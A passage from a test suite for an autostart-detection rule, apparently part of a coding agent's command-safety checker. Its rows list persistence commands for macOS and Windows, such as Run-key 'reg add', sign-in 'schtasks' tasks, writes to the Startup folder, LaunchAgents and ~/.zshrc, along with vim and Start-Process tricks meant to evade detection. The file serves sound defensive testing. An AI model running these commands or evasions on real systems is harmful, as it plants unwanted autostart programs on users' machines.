      on('macos');
      expect(autostartCommand(command, { cwd })).toBeNull();
      expect(level(command, cwd)).toBe('safe');
    });

    it('says the path may be a place, not that it removes an entry or names one, in both languages', () => {
      on('macos');
      const before = getLanguageSetting();
      try {
        setLanguage('zh-CN');
        const zh = autostartCommand('rm ~/Library/$X/x.plist', { cwd })?.reason ?? '';
        expect(zh).toBe('这条命令用到的路径可能是开机自启动位置：路径的一部分要到运行时才确定（由 shell、find 或 xargs 填入）');
        expect(zh).not.toContain('这会移除一个开机自启动项');
        setLanguage('en-US');
        const en = autostartCommand('rm ~/Library/$X/x.plist', { cwd })?.reason ?? '';
        expect(en).toContain('may be a place programs start from');
        expect(en).not.toContain('removes a program');
      } finally {
        setLanguage(before);
      }
    });

    it('[macOS] keeps the holder reason for a name relative to a working folder that holds places', () => {
      on('macos');
      const holder = getI18n().toolResult.commandSafety.warnWritesInAutostartHolder;
      expect(autostartCommand('cp /tmp/agent.plist "$D"', { cwd: '/Users/alice/Library' })).toEqual({ level: 'warn', reason: holder });
      expect(autostartCommand('echo x > "$f"', { cwd: '/Users/alice' })).toEqual({ level: 'warn', reason: holder });
      // A removal there keeps dev's verdict (the 14 rows of re-check 4 are in the group above).
      expect(autostartCommand('rm "$f"', { cwd: '/Users/alice' })).toBeNull();
    });
  });

  describe('re-check 5 (12-02): vim is read by how it is invoked, not by the text of its commands', () => {
    const unclear = () => getI18n().toolResult.commandSafety.warnAutostartUnclear;
    const cwd = '/Users/alice/proj';
    const shell = (name: string) => vi.spyOn(commandShell, 'getCommandShell').mockReturnValue(name);
    afterEach(() => vi.restoreAllMocks());
    const posix = (commands: string[]) => commands.flatMap((command) => [['zsh', command], ['bash', command]] as const);

    it.each(posix([
      'view ~/.zshrc',
      'view -R ~/.zshrc',
      'vim -R ~/.zshrc',
      'nvim -R ~/.zshrc',
      'view +42 ~/.zshrc',
      'view + ~/.zshrc',
      'vim -R +42 ~/.zshrc',
      'vim -u NONE -R ~/.zshrc',
      'vim -R -i NONE ~/.zshrc',
      'vim -R -- ~/.zshrc',
    ]))('[macOS, $SHELL %s] keeps dev\'s verdict for a read: %s', (name, command) => {
      on('macos');
      shell(name);
      expect(autostartCommand(command, { cwd })).toBeNull();
      expect(level(command, cwd)).toBe('safe');
    });

    it.each(posix([
      // -c with its command in the same word (vim 9.1 runs `:w!` here, and the first two write ~/.zshrc)
      "view '-cw!' ~/.zshrc",
      "view '-Rcw!' ~/.zshrc",
      "vim -R '-c%s/^/# /' '-cwq!' ~/.zprofile",
      "view '-csav! ~/Library/LaunchAgents/x.plist' /tmp/x.plist",
      'vim -R -cw ~/.zshrc',
      // a | inside a shell command belongs to the shell
      "view -c '!echo export X=1 | tee -a ~/.zshrc' /tmp/notes.txt",
      "vim -R -c 'r !cat /tmp/agent.plist | tee ~/Library/LaunchAgents/a.plist' /tmp/x",
      // writes of other files: redir, exe, sp + wqa, e + wq, ex itself
      "vim -c 'redir! > ~/Library/LaunchAgents/x.plist' -c 'echo 1' -c 'redir END' -c 'q!' /tmp/notes.txt",
      "ex -sc 'redir! > ~/Library/LaunchAgents/x.plist|echo 1|redir END|q!' /tmp/notes.txt",
      `vim -c "exe 'w! ' . expand('~/.zshrc')" -c 'q!' /tmp/notes.txt`,
      "vim -c 'sp ~/.zshrc' -c 'wqa' /tmp/notes.txt",
      "vim -c 'e ~/.zprofile' -c 'normal! Goexport X=1' -c 'wq' /tmp/notes.txt",
      // shell commands and filters change the buffer or nothing; they asked as writes before
      "view -c '!date' ~/.zshrc",
      "view -c '!ls' ~/Library/LaunchAgents/x.plist",
      "view -c '!cp % /tmp/backup.plist' ~/Library/LaunchAgents/x.plist",
      "view -c '%!sort' ~/.zshrc",
      // write commands, scripts, ex mode and the options that write a file
      "vim -R -c 'wq!' ~/.zshrc",
      "view -c 'sav /tmp/copy' ~/.zshrc",
      "vim -R -c 'set nu' ~/.zshrc",
      "vim -R '+/export' ~/.zshrc",
      'vim -R -S x.vim ~/.zshrc',
      'vim -R -u /tmp/x.vim ~/.zshrc',
      'vim -R -es ~/.zshrc',
      'nvim -R -l x.lua ~/.zshrc',
      'ex -R ~/.zshrc',
    ]))('[macOS, $SHELL %s] asks, and never refuses, when it runs commands or a script and the line names a place: %s', (name, command) => {
      on('macos');
      shell(name);
      expect(autostartCommand(command, { cwd })).toEqual({ level: 'warn', reason: unclear() });
      expect(level(command, cwd)).toBe('warn');
    });

    it.each(posix([
      "vim -R -c 'set nu' /tmp/notes.txt",
      "ex -sc '%s/a/b/|x' /tmp/notes.txt",
      "vim -c 'wq' /tmp/notes.txt",
    ]))('[macOS, $SHELL %s] keeps dev\'s verdict when nothing on the line names a place: %s', (name, command) => {
      on('macos');
      shell(name);
      expect(autostartCommand(command, { cwd })).toBeNull();
    });

    it.each(posix([
      'vim ~/.zshrc',
      'vi ~/.zprofile',
      'nvim ~/.bashrc',
      'gvim ~/.zshrc',
      "vim -c 'set nu' ~/.zshrc",
      "ex -sc '%s/a/b/|x' ~/.zshrc",
    ]))('[macOS, $SHELL %s] still refuses vim not opened read-only on a place, which writes the file it opens: %s', (name, command) => {
      on('macos');
      shell(name);
      expect(autostartCommand(command, { cwd })?.level).toBe('block');
    });

    it.each([
      ['vim -R $PROFILE', null],
      ['view +42 $PROFILE', null],
      ["view '-cw!' $PROFILE", 'warn'],
      ['view "-cw!" $PROFILE', 'warn'],
      ['vim -R -c "set nu" $PROFILE', 'warn'],
      ['vim -R -c "wq!" $PROFILE', 'warn'],
      ["view -c '!dir' $PROFILE", 'warn'],
      [`vim -R -c '!type C:\\tmp\\run.bat | more > "%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\run.bat"' C:\\tmp\\a.txt`, 'warn'],
      ['vim $PROFILE', 'block'],
    ] as const)('[Windows] reads vim the same way under PowerShell: %s', (command, expected) => {
      on('windows');
      const verdict = autostartCommand(command, { cwd: 'C:\\proj' });
      expect(verdict?.level ?? null).toBe(expected);
      if (expected === 'warn') expect(verdict?.reason).toBe(unclear());
    });
  });

  describe('re-check 6 (12-02): vim is a read only when every word is read, and the files of any other vim are checked', () => {
    const reasons = () => getI18n().toolResult.commandSafety;
    const cwd = '/Users/alice/proj';
    const shell = (name: string) => vi.spyOn(commandShell, 'getCommandShell').mockReturnValue(name);
    afterEach(() => vi.restoreAllMocks());
    const posix = <T extends unknown[]>(rows: T[]) => rows.flatMap((row) => [['zsh', ...row], ['bash', ...row]]);

    it.each(posix([
      ["vim -R -c 'w!' ~/$rc", cwd, 'warnMayBeAutostart'],
      [`view -c 'w!' "$HOME/Library/$X/x.plist"`, cwd, 'warnMayBeAutostart'],
      ['vim -R +w ~/Library/$X/x.plist', cwd, 'warnMayBeAutostart'],
      ["ex -R -c 'wq!' ~/$rc", cwd, 'warnMayBeAutostart'],
      ["vim -R -c 'set nu' ~/$rc", cwd, 'warnMayBeAutostart'],
      [`view -c 'wq!' "$f"`, '/Users/alice', 'warnWritesInAutostartHolder'],
      // control: vim opened writable
      ["vim -c 'wq!' ~/$rc", cwd, 'warnMayBeAutostart'],
    ] as const))('[macOS, $SHELL %s] checks the files of a read-only vim that runs commands as files it may write: %s (cwd %s)', (name, command, where, reason) => {
      on('macos');
      shell(name);
      expect(autostartCommand(command, { cwd: where })).toEqual({ level: 'warn', reason: reasons()[reason] });
      expect(level(command, where)).toBe('warn');
    });

    it('[Windows] checks the files of a read-only vim that runs commands as files it may write', () => {
      on('windows');
      const command = `vim -R -c 'wq!' "${STARTUP.replace('\\Startup', '\\$x')}\\run.bat"`;
      expect(command).toBe(`vim -R -c 'wq!' "$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\$x\\run.bat"`);
      expect(autostartCommand(command, { cwd: 'C:\\proj' })).toEqual({ level: 'warn', reason: reasons().warnMayBeAutostart });
    });

    it.each(posix([
      ["o='-cw!'; view $o ~/.zshrc"],
      [`o='-cw!'; view "$o" ~/.zshrc`],
      ['view $(printf %s -cw!) ~/.zshrc'],
      ['view `echo -cw!` ~/.zshrc'],
      ['vim -R "${VIMOPTS}" ~/Library/LaunchAgents/x.plist'],
      // controls: the option is written out
      ["view $'-cw!' ~/.zshrc"],
      ['view \\-cw\\! ~/.zshrc'],
      ["view {-c,'w!'} ~/.zshrc"],
    ]))('[macOS, $SHELL %s] takes a word that may turn into an option for no read: %s', (name, command) => {
      on('macos');
      shell(name);
      expect(autostartCommand(command, { cwd })).toEqual({ level: 'warn', reason: reasons().warnAutostartUnclear });
    });

    it.each([
      "$o = '-cw!'; view $o $PROFILE",
      "$a = '-c','w!'; vim -R $a $PROFILE",
      "$a = @('-cw!'); vim -R @a $PROFILE",
      'vim -R ("-c" + "w!") $PROFILE',
    ])('[Windows] takes a variable, an array, a splat or an expression for no read: %s', (command) => {
      on('windows');
      expect(autostartCommand(command, { cwd: 'C:\\proj' })).toEqual({ level: 'warn', reason: reasons().warnAutostartUnclear });
    });

    it.each(posix([
      ['view ~/$rc', 'warnMayBeAutostart'],
      ['view $HOME/.zshrc', 'warnAutostartUnclear'],
    ] as const))('[macOS, $SHELL %s] takes an unquoted variable, which bash may split into an option, for no read: %s', (name, command, reason) => {
      on('macos');
      shell(name);
      expect(autostartCommand(command, { cwd })).toEqual({ level: 'warn', reason: reasons()[reason] });
    });

    it.each(posix([
      ['vim -Rn ~/.zshrc'],
      ['vim -R -n ~/.zshrc'],
      ['vim -M ~/.zshrc'],
      ['vim -nM ~/.zprofile'],
      ['view "$HOME/.zshrc"'],
      ['view ~/"$rc"'],
      ['vim -R -u NONE -i NONE +5 ~/.zshrc'],
      ['vim -R -- -c ~/.zshrc'],
    ]))('[macOS, $SHELL %s] keeps dev\'s verdict for a read: %s', (name, command) => {
      on('macos');
      shell(name);
      expect(autostartCommand(command, { cwd })).toBeNull();
      expect(level(command, cwd)).toBe('safe');
    });

    it.each(['vim -R $PROFILE', 'view.exe $PROFILE', 'vim -M $PROFILE', 'vim -Rn -- $PROFILE'])('[Windows] keeps dev\'s verdict for a read: %s', (command) => {
      on('windows');
      expect(autostartCommand(command, { cwd: 'C:\\proj' })).toBeNull();
    });

    it.each(posix([
      // -c and -T take the next word, so -R is a value and the file is opened writable
      ['vim -c -R ~/.zshrc'],
      ['vim -T -R ~/.zshrc'],
      // vimdiff is vim -d
      ['vimdiff ~/.zshrc /tmp/zshrc.new'],
      ['vim -d ~/.zshrc /tmp/zshrc.new'],
      // the file -W, -w or --startuptime names is written (vim 9.1 leaves a -W file empty), and the -i
      // file when it is missing or empty; nobody needs any of them aimed at a place
      ['vim -R -W ~/.zshrc /tmp/notes.txt'],
      ['vim -R -w ~/.zshrc /tmp/notes.txt'],
      ['vim -R -i ~/.zshrc /tmp/notes.txt'],
      ['vim -R --startuptime ~/.zshrc /tmp/notes.txt'],
    ]))('[macOS, $SHELL %s] refuses: %s', (name, command) => {
      on('macos');
      shell(name);
      expect(autostartCommand(command, { cwd })?.level).toBe('block');
    });

    it.each(posix([
      ['vimdiff -R ~/.zshrc /tmp/zshrc.new'],
      ['vim -R -d ~/.zshrc /tmp/zshrc.new'],
    ]))('[macOS, $SHELL %s] asks about a read-only diff, as for vim -R -d: %s', (name, command) => {
      on('macos');
      shell(name);
      expect(autostartCommand(command, { cwd })).toEqual({ level: 'warn', reason: reasons().warnAutostartUnclear });
    });

    it.each([
      ['find ~ -name .DS_Store -delete', '/Users/alice'],
      ["find ~ -name '*.pyc' -delete", '/Users/alice'],
      ['python3 -m venv ~/$venv', cwd],
      ['docker run -v "$HOME/$p:/app" img', cwd],
    ])('[macOS] asks with the reason that find, xargs or the shell fill part of the path in: %s', (command, where) => {
      on('macos');
      expect(autostartCommand(command, { cwd: where })).toEqual({ level: 'warn', reason: reasons().warnMayBeAutostart });
      expect(reasons().warnMayBeAutostart).toContain('find or xargs');
    });
  });
  describe('re-check 7 (12-02): the files vim logs to are written, and a vim word is read as it is written', () => {
    const reasons = () => getI18n().toolResult.commandSafety;
    const cwd = '/Users/alice/proj';
    const shell = (name: string) => vi.spyOn(commandShell, 'getCommandShell').mockReturnValue(name);
    afterEach(() => vi.restoreAllMocks());
    const posix = <T extends unknown[]>(rows: T[]) => rows.flatMap((row) => [['zsh', ...row], ['bash', ...row]]);

    it.each(posix([
      ['vim -V20/Users/alice/.zshrc /tmp/x'],
      ['vim -R -V20/Users/alice/.zshrc /tmp/x'],
      ['view -V1/Users/alice/Library/LaunchAgents/x.plist /tmp/x'],
      ['vim -RV0/Users/alice/.zprofile /tmp/x'],
      ['vim -R -V20$HOME/.zshrc /tmp/x'],
      ['view "-V20$HOME/.zshrc" /tmp/x'],
      ['vim -R --log ~/.zshrc /tmp/x'],
      ['view --log "$HOME/Library/LaunchAgents/x.plist" /tmp/x'],
    ]))('[macOS, $SHELL %s] refuses a place named as the file -V<N> or --log logs to, which vim appends to: %s', (name, command) => {
      on('macos');
      shell(name);
      expect(autostartCommand(command, { cwd })?.level).toBe('block');
    });

    it.each([
      'vim -R -V20$PROFILE C:\\tmp\\x.txt',
      'vim -R --log $PROFILE C:\\tmp\\x.txt',
      `view -V1"${STARTUP}\\run.bat" C:\\tmp\\x.txt`,
    ])('[Windows] refuses a place named as the file -V<N> or --log logs to: %s', (command) => {
      on('windows');
      expect(autostartCommand(command, { cwd: 'C:\\proj' })?.level).toBe('block');
    });

    it.each(posix([
      ['vim -R -V20$HOME/$rc /tmp/x', cwd, 'warnMayBeAutostart'],
      ['vim -R --log ~/$rc /tmp/x', cwd, 'warnMayBeAutostart'],
      ['vim -R --log "$f" /tmp/x', '/Users/alice', 'warnWritesInAutostartHolder'],
      ['view -V1"$f" /tmp/x', '/Users/alice', 'warnWritesInAutostartHolder'],
    ] as const))('[macOS, $SHELL %s] gives a log file the check of any file vim writes: %s (cwd %s)', (name, command, where, reason) => {
      on('macos');
      shell(name);
      expect(autostartCommand(command, { cwd: where })).toEqual({ level: 'warn', reason: reasons()[reason] });
    });

    it.each(posix([
      ['vim -R -V20/tmp/vim.log /tmp/notes.txt', null],
      ['vim -R --log /tmp/vim.log /tmp/notes.txt', null],
      // -V with no file only prints; the line still runs what the rule does not read
      ['vim -R -V20 ~/.zshrc', 'warn'],
    ] as const))('[macOS, $SHELL %s] keeps its verdict for a log file elsewhere: %s', (name, command, expected) => {
      on('macos');
      shell(name);
      expect(autostartCommand(command, { cwd })?.level ?? null).toBe(expected);
    });

    it.each(posix([
      ['view -W~/.zshrc /tmp/notes.txt'],
      ['vim -R -i~/.zlogin /tmp/notes.txt'],
    ]))('[macOS, $SHELL %s] reads a value glued to -W or -i as theirs and its ~ as the home folder, though vim takes a glued value only for -c, -t and -q (stricter only on a line vim will not run): %s', (name, command) => {
      on('macos');
      shell(name);
      expect(autostartCommand(command, { cwd })?.level).toBe('block');
    });

    it.each(posix([
      ['view ./"$f" ~/.zshrc'],
      ['view "./$f" ~/.zshrc'],
      ['vim -R ../"$f" ~/.zshrc'],
    ]))('[macOS, $SHELL %s] keeps dev\'s verdict for a word that starts as written, which cannot turn into an option: %s', (name, command) => {
      on('macos');
      shell(name);
      expect(autostartCommand(command, { cwd })).toBeNull();
      expect(level(command, cwd)).toBe('safe');
    });

    it('[Windows] keeps dev\'s verdict for a word that starts as written: view .\\$f $PROFILE', () => {
      on('windows');
      expect(autostartCommand('view .\\$f $PROFILE', { cwd: 'C:\\proj' })).toBeNull();
    });

    it.each(posix([
      ['view "-$o" ~/.zshrc'],
      ['vim -R "-R$o" ~/.zshrc'],
      ['view -`echo c`w! ~/.zshrc'],
    ]))('[macOS, $SHELL %s] takes an option word with a part only the shell knows for no read: %s', (name, command) => {
      on('macos');
      shell(name);
      expect(autostartCommand(command, { cwd })).toEqual({ level: 'warn', reason: reasons().warnAutostartUnclear });
    });

    it.each(posix([
      ['view "$f"'],
      ['vim -R "$f"'],
      ['ls | xargs -I{} view {}'],
    ]))('[macOS, $SHELL %s] asks in the home folder about a name that may turn into an option (a cost), and keeps dev\'s verdict elsewhere: %s', (name, command) => {
      on('macos');
      shell(name);
      expect(autostartCommand(command, { cwd: '/Users/alice' })).toEqual({ level: 'warn', reason: reasons().warnWritesInAutostartHolder });
      expect(level(command, cwd)).toBe('safe');
    });
  });

  describe("re-check 8 (12-09): Shawn's rows", () => {
    const reasons = () => getI18n().toolResult.commandSafety;
    const shell = (name: string | null) => vi.spyOn(commandShell, 'getCommandShell').mockReturnValue(name);
    afterEach(() => vi.restoreAllMocks());

    describe('1. Start-Process hands its program the elements of -ArgumentList as one command line, which the program splits', () => {
      it.each([
        `Start-Process reg.exe -ArgumentList "add ${RUN_KEY_REG} /v x /d calc /f"`,
        `Start-Process reg.exe 'add ${RUN_KEY_REG} /v x /d calc /f'`,
        `start reg 'add ${RUN_KEY_REG} /v x /d calc /f'`,
        `Start-Process reg -ArgumentList 'add','${RUN_KEY_REG}','/v','x','/d','calc'`,
        `Start-Process schtasks -ArgumentList '/create /tn x /tr calc /sc onlogon'`,
        `Start-Process schtasks -ArgumentList '/create','/tn','x','/tr','calc','/sc','onlogon'`,
        // control: the same reg command, a blank after each comma
        `Start-Process reg -ArgumentList 'add', '${RUN_KEY_REG}', '/v', 'x', '/d', 'calc'`,
        // a comma that starts the next word, the list named with a colon or by its alias, a quoted key
        `Start-Process reg -ArgumentList 'add' ,'${RUN_KEY_REG}','/v','x','/d','calc'`,
        `Start-Process -FilePath reg -ArgumentList:'add','${RUN_KEY_REG}','/v','x','/d','calc'`,
        `Start-Process reg -Args 'add ${RUN_KEY_REG} /v x /d calc /f'`,
        `Start-Process reg -Wait -ArgumentList 'add "${RUN_KEY_REG}" /v x /d calc /f'`,
        `Start-Process -FilePath reg 'add ${RUN_KEY_REG} /v x /d calc /f'`,
        `Start-Process -Arg 'add ${RUN_KEY_REG} /v x /d calc /f' -FilePath reg`,
        `Start-Process "C:\\Windows\\System32\\reg.exe" "add ${RUN_KEY_REG} /v x /d calc /f"`,
        // a program the list starts: its own words are read in its own way
        "Start-Process powershell -ArgumentList '-NoProfile','-Command','Set-ItemProperty -Path HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run -Name x -Value calc'",
        `Start-Process cmd -ArgumentList '/c','copy C:\\x.bat "${STARTUP.replace('$env:APPDATA', '%APPDATA%')}\\"'`,
        // cmd's start: its title and switches come before the program
        `cmd /c start /b reg add ${RUN_KEY_REG} /v x /d calc /f`,
        `cmd /c start "" /d C:\\ /wait reg add ${RUN_KEY_REG} /v x /d calc /f`,
      ])('[Windows] refuses: %s', (command) => {
        on('windows');
        expect(analyzeCommand(command)).toMatchObject({ level: 'block', reason: reasons().blockAutostart });
      });

      it.each([
        `Start-Process schtasks -ArgumentList '/create /tn x /tr calc /sc daily'`,
        `Start-Process schtasks '/create','/tn','x','/tr','calc','/sc','daily'`,
      ])('[Windows] asks about a task whose trigger is not a sign-in, as for schtasks itself: %s', (command) => {
        on('windows');
        expect(autostartCommand(command)).toEqual({ level: 'warn', reason: reasons().warnScheduledTask });
      });

      it.each([
        `Start-Process reg -ArgumentList $a, '${RUN_KEY_REG}'`,
        `Start-Process reg -ArgumentList @('add','${RUN_KEY_REG}','/v','x','/d','calc')`,
        `Start-Process reg -ArgumentList "add ${RUN_KEY_REG} /v $name /d calc"`,
        `Start-Process $exe -ArgumentList 'add','${RUN_KEY_REG}'`,
      ])('[Windows] asks when the line names a place and the list or the program holds what only PowerShell knows: %s', (command) => {
        on('windows');
        expect(autostartCommand(command)).toEqual({ level: 'warn', reason: reasons().warnAutostartUnclear });
      });

      it.each([
        "Start-Process notepad.exe -ArgumentList 'C:\\notes.txt'",
        "Start-Process notepad 'C:\\Users\\alice\\notes.txt'",
        "Start-Process reg -ArgumentList 'query','HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run'",
        "Start-Process msedge 'https://example.com/a,b'",
      ])('[Windows] keeps dev\'s verdict for a program that writes no place: %s', (command) => {
        on('windows');
        expect(autostartCommand(command)).toBeNull();
      });
    });

    describe('3. a recursive copy writes into the folder it makes or merges into', () => {
      it.each([
        ['cp -r /tmp/src/Library ~', undefined],
        ['cp -R /tmp/src/.config ~', undefined],
        ['rsync -a /tmp/src/Library ~', undefined],
        ['cp -r /tmp/src/Library .', '/Users/alice'],
        ['cp -a /tmp/src/Library ~/', undefined],
        ['rsync -r /tmp/src/.config ~/', undefined],
        ['scp -r host:src/Library ~', undefined],
        ['ditto /tmp/src/Library ~/Library', undefined],
      ] as const)('[macOS] asks with the reason of a write into a folder that holds a place: %s (cwd %s)', (command, cwd) => {
        on('macos');
        expect(autostartCommand(command, { cwd })).toEqual({ level: 'warn', reason: reasons().warnWritesInAutostartHolder });
      });

      it('[Windows] asks for Copy-Item -Recurse into $env:USERPROFILE\\AppData', () => {
        on('windows');
        expect(autostartCommand('Copy-Item C:\\src\\Roaming -Destination $env:USERPROFILE\\AppData -Recurse -Force'))
          .toEqual({ level: 'warn', reason: reasons().warnWritesInAutostartHolder });
      });

      it.each([
        'cp -R /tmp/LaunchAgents ~/Library',
        'cp -r /tmp/src/LaunchAgents ~/Library/',
        'rsync -a /tmp/src/LaunchAgents ~/Library',
      ])('[macOS] still refuses a copy whose folder is an autostart place: %s', (command) => {
        on('macos');
        expect(autostartCommand(command)?.level).toBe('block');
      });

      it('[Windows] still refuses Copy-Item -Recurse of a Startup folder into place', () => {
        on('windows');
        expect(autostartCommand('Copy-Item C:\\src\\Startup -Destination "$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs" -Recurse')?.level).toBe('block');
      });

      it.each([
        'cp /tmp/src/Library ~',
        'cp -r /tmp/src/proj ~',
        'cp -r /tmp/src/Library ~/backup/',
        'rsync -a /tmp/src/Library /tmp/dest/',
      ])('[macOS] keeps dev\'s verdict for a copy that is not recursive, or whose folder holds no place: %s', (command) => {
        on('macos');
        expect(autostartCommand(command)).toBeNull();
      });

      it('[Windows] keeps dev\'s verdict for Copy-Item without -Recurse, which copies the folder alone', () => {
        on('windows');
        expect(autostartCommand('Copy-Item C:\\src\\Roaming -Destination $env:USERPROFILE\\AppData')).toBeNull();
      });
    });

    describe('4. scp and rsync name a remote source after the host', () => {
      it.each([
        'scp host:.zshrc ~',
        'scp user@host:.zprofile ~/',
        'rsync -a host:.zshrc ~/',
        'scp host:Library/LaunchAgents/x.plist ~/Library/LaunchAgents/',
        // control
        'scp host:/home/u/.zshrc ~/',
      ])('[macOS] refuses: %s', (command) => {
        on('macos');
        expect(autostartCommand(command)?.level).toBe('block');
      });

      it.each(['scp host:notes.txt ~', 'rsync -a user@host:.zshrc /tmp/'])('[macOS] keeps dev\'s verdict: %s', (command) => {
        on('macos');
        expect(autostartCommand(command)).toBeNull();
      });
    });

    describe('5. patch writes the files its patch names in the folder of -d, else the working folder', () => {
      it.each([
        ['patch -d ~ -p1 < /tmp/x.patch', undefined],
        ['cd ~ && patch -p1 < /tmp/x.patch', undefined],
        ['patch -d ~/Library -p1 < /tmp/x.patch', undefined],
        ['patch --directory=$HOME -p1 -i /tmp/x.patch', undefined],
        ['patch -p1 < /tmp/x.patch', '/Users/alice'],
      ] as const)('[macOS] asks as git apply does there: %s (cwd %s)', (command, cwd) => {
        on('macos');
        expect(autostartCommand(command, { cwd })).toEqual({ level: 'warn', reason: reasons().warnWritesInAutostartHolder });
        expect(analyzeCommand(command, { cwd }).level).toBe('warn');
      });

      it('[macOS] the control: git apply in the home folder asks', () => {
        on('macos');
        expect(autostartCommand('git apply -p1 /tmp/x.patch', { cwd: '/Users/alice' }))
          .toEqual({ level: 'warn', reason: reasons().warnWritesInAutostartHolder });
      });

      it.each([
        ['patch -d ~ .zshrc < /tmp/x.patch', undefined],
        ['patch -d ~/Library/LaunchAgents -p1 < /tmp/x.patch', undefined],
        ['patch -p1 < /tmp/x.patch', '/Users/alice/Library/LaunchAgents'],
      ] as const)('[macOS] refuses where the file or the folder is a place: %s (cwd %s)', (command, cwd) => {
        on('macos');
        expect(autostartCommand(command, { cwd })?.level).toBe('block');
      });

      it.each([
        ['patch -p1 < /tmp/x.patch', '/Users/alice/proj'],
        ['patch -d /Users/alice/proj -p1 < /tmp/x.patch', undefined],
        ['patch -d ~/proj notes.txt < /tmp/x.patch', undefined],
      ] as const)('[macOS] keeps dev\'s verdict elsewhere: %s (cwd %s)', (command, cwd) => {
        on('macos');
        expect(autostartCommand(command, { cwd })).toBeNull();
      });
    });

    describe('6. at and batch run the text they read as a shell script', () => {
      it.each([
        "echo 'cp /tmp/a.plist ~/Library/LaunchAgents/' | at now",
        'at now + 1 minute <<EOF\ncp /tmp/a.plist ~/Library/LaunchAgents/\nEOF',
        "echo 'echo x >> ~/.zshrc' | batch",
        'at -f /tmp/job.sh now ~/.zshrc',
      ])('[macOS] asks when the line names a place: %s', (command) => {
        on('macos');
        expect(autostartCommand(command)).toEqual({ level: 'warn', reason: reasons().warnAutostartUnclear });
      });

      it.each(["echo 'make build' | at now", 'atq', 'at -l'])('[macOS] keeps dev\'s verdict when it names none: %s', (command) => {
        on('macos');
        expect(autostartCommand(command)).toBeNull();
      });
    });

    describe('7. a $SHELL not read yet, or not readable, is a shell the rule does not model', () => {
      it('[macOS] asks about a line that names a place, and refuses what zsh / bash would refuse', () => {
        on('macos');
        shell(null);
        expect(autostartCommand("echo 'it\\'s fine'; cp /tmp/a.plist ~/Library/LaunchAgents/")).toEqual({ level: 'warn', reason: reasons().warnAutostartUnclear });
        expect(autostartCommand('cat ~/.zshrc')).toEqual({ level: 'warn', reason: reasons().warnAutostartUnclear });
        expect(autostartCommand('cp /tmp/a.plist ~/Library/LaunchAgents/')?.level).toBe('block');
        expect(autostartCommand('ls /tmp')).toBeNull();
      });

      it('[Windows] reads PowerShell whatever the shell state', () => {
        on('windows');
        shell(null);
        expect(autostartCommand(`Get-ChildItem "${STARTUP}"`)).toBeNull();
      });
    });

    describe('qlmanage -p only shows a preview', () => {
      it.each([
        `qlmanage -p ${PLIST}`,
        'qlmanage -p ~/.zshrc 2>/dev/null',
      ])('[macOS] keeps dev\'s verdict: %s', (command) => {
        on('macos');
        expect(autostartCommand(command)).toBeNull();
        expect(analyzeCommand(command).level).toBe('safe');
      });

      it.each([
        `qlmanage -t -o ~/Library/LaunchAgents ${PLIST}`,
        `qlmanage -t ${PLIST}`,
      ])('[macOS] asks for the thumbnail forms, which write files: %s', (command) => {
        on('macos');
        expect(autostartCommand(command)?.level).toBe('warn');
      });
    });
  });

  describe("re-check 9 (12-11): Shawn's rows", () => {
    const reasons = () => getI18n().toolResult.commandSafety;
    const CMD_STARTUP = STARTUP.replace('$env:APPDATA', '%APPDATA%');
    const PROGRAMS = '$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs';

    describe("1. cmd's start runs its program in the folder of /d, as after cd", () => {
      it.each([
        `cmd /c start /d "${CMD_STARTUP}" cmd /c copy C:\\x.bat .`,
        `cmd /c start "" /d "${CMD_STARTUP}" xcopy C:\\x.bat .`,
        `cmd /c start /b /d "${CMD_STARTUP}" cmd /c "echo calc > x.bat"`,
        // control: the same folder given by Set-Location
        `Set-Location "${STARTUP}"; Start-Process cmd -ArgumentList '/c copy C:\\x.bat .'`,
      ])('[Windows] refuses: %s', (command) => {
        on('windows');
        expect(analyzeCommand(command)).toMatchObject({ level: 'block', reason: reasons().blockAutostart });
      });

      it('[Windows] reads notepad started in a place as notepad given the file in that place, a program that only opens a file for the user', () => {
        on('windows');
        expect(level(`cmd /c start /d "${CMD_STARTUP}" notepad x.bat`)).toBe(level(`notepad "${STARTUP}\\x.bat"`));
        expect(level(`cmd /c start /d "${CMD_STARTUP}" notepad x.bat`)).toBe(level(`Set-Location "${STARTUP}"; notepad x.bat`));
      });

      it('[Windows] keeps dev\'s verdict for a program started in a folder that is no place', () => {
        on('windows');
        expect(level('cmd /c start /d C:\\proj npm run dev')).toBe('safe');
      });
    });

    describe('2. Start-Process writes the files of -RedirectStandardOutput and -RedirectStandardError, and runs its program in -WorkingDirectory', () => {
      it.each([
        `Start-Process cmd '/c echo calc' -RedirectStandardOutput "${STARTUP}\\x.bat"`,
        `Start-Process cmd '/c echo calc' -rso "${STARTUP}\\x.bat"`,
        `Start-Process cmd '/c echo calc 1>&2' -RedirectStandardError "${STARTUP}\\x.bat"`,
        "Start-Process cmd '/c echo calc' -RedirectStandardOutput $PROFILE",
        `Start-Process cmd -WorkingDirectory "${STARTUP}" -ArgumentList '/c copy C:\\x.bat .'`,
        `Start-Process xcopy -WorkingDirectory "${STARTUP}" -ArgumentList 'C:\\x.bat','.'`,
        // control: the same write by a redirection of the shell
        `ipconfig > "${STARTUP}\\x.bat"`,
      ])('[Windows] refuses: %s', (command) => {
        on('windows');
        expect(analyzeCommand(command)).toMatchObject({ level: 'block', reason: reasons().blockAutostart });
      });

      it.each([
        "Start-Process node -ArgumentList 'server.js' -RedirectStandardOutput out.log -RedirectStandardError err.log",
        "Start-Process node -WorkingDirectory C:\\proj -ArgumentList 'server.js'",
      ])('[Windows] keeps dev\'s verdict for output files and folders that are no place: %s', (command) => {
        on('windows');
        expect(autostartCommand(command)).toBeNull();
      });
    });

    describe('3. Copy-Item reads -r and -rec as -Recurse, before or after the paths', () => {
      it.each([
        `cp -r C:\\src\\Startup "${PROGRAMS}"`,
        `cp C:\\src\\Startup "${PROGRAMS}" -r`,
        `Copy-Item -rec C:\\src\\Startup "${PROGRAMS}"`,
      ])('[Windows] refuses a copy of a Startup folder into place: %s', (command) => {
        on('windows');
        expect(autostartCommand(command)?.level).toBe('block');
      });

      it.each([
        'cp -r C:\\src\\Roaming $env:USERPROFILE\\AppData',
        'Copy-Item -r C:\\src\\Roaming $env:USERPROFILE\\AppData',
        'Copy-Item C:\\src\\Roaming $env:USERPROFILE\\AppData -rec',
